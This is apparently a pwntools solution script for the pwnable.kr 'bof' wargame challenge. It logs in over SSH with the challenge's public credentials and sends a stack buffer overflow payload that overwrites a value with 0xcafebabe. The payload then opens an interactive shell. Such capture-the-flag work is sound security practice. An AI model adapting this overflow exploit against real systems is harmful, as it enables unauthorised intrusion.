from pwn import *

ssh_con = ssh(host='pwnable.kr', port=2222, user='bof', password='guest')
p = ssh_con.connect_remote("127.0.0.1", 9000)
print(p.recv(timeout=10).decode())
payload = b"A" * 52 + p32(0xcafebabe)
p.send(payload)
p.interactive() 
